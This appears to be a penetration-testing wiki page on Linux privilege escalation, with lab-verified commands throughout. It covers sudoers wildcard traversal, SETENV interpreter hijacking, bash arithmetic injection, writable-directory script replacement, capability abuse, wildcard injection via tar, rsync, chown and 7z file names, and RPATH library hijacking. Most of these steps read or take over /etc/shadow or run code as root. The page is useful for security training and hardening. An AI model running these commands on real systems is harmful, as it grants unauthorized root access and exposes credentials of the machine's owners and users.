# Privilege Escalation

{% hint style="info" %}
Every technique on this page was reproduced in a lab before being written down: Ubuntu 24.04, sudo 1.9.15p5, bash 5.2.21, Python 3.12.3, Perl 5.38.2, GNU tar 1.35, rsync 3.2.7, 7-Zip 23.01 and p7zip 16.02. Where a commonly copied variant did **not** work, it is stated.
{% endhint %}

## Sudo

### Wildcards in sudoers arguments

In a sudoers rule, `*` in the arguments matches any characters, including `/` and spaces. A rule that looks restricted to one directory is not.

```bash
#sudo -l
#(root) NOPASSWD: /usr/bin/cat /var/log/*

#Path traversal
sudo cat /var/log/../../etc/shadow

#Extra argument (the wildcard also matches the space)
sudo cat /var/log/syslog /etc/shadow
```

### SETENV tag: interpreter environment variables

If `sudo -l` shows `SETENV:` on a rule, variables given on the command line skip the sudo environment blacklist. Any script run by an interpreter becomes code execution. Without `SETENV` the same commands fail with `sorry, you are not allowed to set the following environment variables`.

```bash
#sudo -l
#(root) SETENV: NOPASSWD: /opt/scripts/backup.py, /opt/scripts/report.pl, /opt/scripts/clean.sh

#Python script: hijack any module it imports (here "import shutil")
mkdir /tmp/pp
echo 'import os;os.system("id")' > /tmp/pp/shutil.py
sudo PYTHONPATH=/tmp/pp /opt/scripts/backup.py

#Perl script, no file needed: -d loads the debugger, PERL5DB replaces its code
sudo PERL5OPT=-d PERL5DB='BEGIN{system("id")}' /opt/scripts/report.pl

#Perl script, alternative: force a module load
mkdir /tmp/pl
echo 'system("id");1;' > /tmp/pl/x.pm
sudo PERL5OPT=-Mx PERL5LIB=/tmp/pl /opt/scripts/report.pl

#Bash script: BASH_ENV is sourced before the script starts
echo id > /tmp/e.sh
sudo BASH_ENV=/tmp/e.sh /opt/scripts/clean.sh
```

### Bash arithmetic injection

Bash evaluates array subscripts inside arithmetic contexts, so a "numeric" argument can carry a command substitution. Quoting the variable does not prevent it.

```bash
#/opt/scripts/check.sh (allowed in sudoers as: /opt/scripts/check.sh *)
#!/bin/bash
if [[ "$1" -eq 0 ]]; then echo "zero"; fi

#Exploit
sudo /opt/scripts/check.sh 'x[$(id >&2)]'
```

Constructs that executed the payload in bash 5.2.21:

```bash
[[ "$1" -eq 0 ]]              #Also -ne -gt -ge -lt -le
(( $1 > 0 ))
echo $(( $1 + 1 ))
let "n=$1"
declare -i n; n=$1
echo ${array[$1]}
echo ${string:$1:1}
[[ -v "$1" ]]
test -v "$1"
read -r n <<< "$1"; [[ $n -gt 5 ]] #Same sink, input coming from read
```

Constructs that did **not** execute it:

```bash
[ "$1" -eq 0 ]                #Single bracket: "integer expression expected"
printf %d "$1"
[[ "$1" == 0 ]]               #String comparison
```

### Script not writable, but its directory is

Write permission on the directory is enough: files can be renamed and replaced even when they belong to root.

```bash
#sudo -l
#(root) NOPASSWD: /opt/app/main.py
#ls -ld /opt/app            -> drwxrwxr-x root low
#ls -l /opt/app/main.py     -> -rwxr-xr-x root root

#Option 1: replace the script
mv /opt/app/main.py /opt/app/main.py.bak
printf '#!/bin/sh\nid\n' > /opt/app/main.py
chmod +x /opt/app/main.py
sudo /opt/app/main.py

#Option 2 (Python): the script directory is the first entry of sys.path
#main.py does "import json"
echo 'import os;os.system("id")' > /opt/app/json.py
sudo /opt/app/main.py
#Leaves a root-owned /opt/app/__pycache__/json.cpython-*.pyc behind
```

## Capabilities

```bash
#Find binaries with capabilities
getcap -r / 2>/dev/null
```

```bash
#cap_setuid (interpreter): become root
python3 -c 'import os;os.setuid(0);os.system("id")'

#cap_dac_read_search (tar): read any file
tar -cf - /etc/shadow 2>/dev/null | tar -xOf -

#cap_chown (interpreter): own any file, then read or edit it
python3 -c 'import os;os.chown("/etc/shadow",os.getuid(),-1)'

#cap_fowner (interpreter): chmod any file
python3 -c 'import os;os.chmod("/etc/shadow",0o666)'
```

## Wildcard Injection

A privileged job runs a command with `*` inside a directory where you can create files. File names starting with `-` are parsed as options.

### tar

```bash
#Root job: cd /srv/tar && tar czf /backup/b.tgz *
cd /srv/tar
printf '#!/bin/sh\nid > /tmp/tar.pwn\n' > x.sh
touch -- "--checkpoint=1" "--checkpoint-action=exec=sh x.sh"
```

### rsync

Only works when the root job uses a **remote** source or destination, because `-e` sets the remote shell. With a local copy (`rsync -a * /backup/`) the payload did not run.

```bash
#Root job: cd /srv/rsync && rsync -a * backup@10.0.0.5:/data
cd /srv/rsync
printf '#!/bin/sh\nid > /tmp/rsync.pwn\n' > x.sh
touch -- "-e sh x.sh"
```

### chown

`--reference` replaces the owner given by root with the owner of your file, and a symlink named on the command line is followed. Works without `-R`. With `chown -R` the symlink was not followed and the target stayed untouched.

```bash
#Root job: cd /srv/chown && chown nobody:nogroup *
cd /srv/chown
touch ref
touch -- --reference=ref
ln -s /etc/shadow s
#After the job runs: /etc/shadow belongs to you (user and group)
```

### 7z

`@file` is a listfile: 7z reads file names from it and prints each one that does not exist in a warning. Pointing it at a symlink leaks the target line by line.

```bash
#Root job: cd /srv/7z && 7z a /backup/b.7z *
cd /srv/7z
touch @y
ln -s /root/secret.txt y
#Job output:
#Scan WARNINGS for files and folders:
#SECRETLINE-123 : errno=2 : No such file or directory
```

Limits found while testing:

* p7zip 16.02 (`7za`): works with and without `--` before the wildcard.
* 7-Zip 23.01: works only without `--`. With `-- *` the file `@y` is archived as a normal file.
* You need to see the job output (log, mail, terminal).
* A file with any line containing `*` or `?` leaks nothing, so `/etc/shadow` does not leak. Lines containing `/` are cut at the first `/`, so SSH keys leak only partially. Good for tokens, passwords and flags.
* 7-Zip 23.01 follows symlinks by default: the archive stores the content of the target (`/etc/shadow` included). Useful if the resulting archive is readable. p7zip 16.02 stores the link itself.

## SUID

### Library search path (RPATH / RUNPATH) in a writable directory

```bash
#Look for a library path you can write to
readelf -d /opt/suid/status | grep -E 'NEEDED|RPATH|RUNPATH'
# (NEEDED)  Shared library: [libhello.so]
# (RUNPATH) Library runpath: [/opt/suid/lib]
ls -ld /opt/suid/lib

#Build a library with the same name. Export the symbols the binary needs (here hello)
cat > /tmp/h.c << 'EOF'
#include <unistd.h>
#include <stdlib.h>
void hello(void){setuid(0);setgid(0);system("id");}
EOF
gcc -shared -fPIC -o /opt/suid/lib/libhello.so /tmp/h.c
/opt/suid/status
```

Both `RPATH` and `RUNPATH` are honored for SUID binaries and take priority over the system copy of the library.

## Groups

```bash
#shadow group: read the password hashes
id
cat /etc/shadow
```
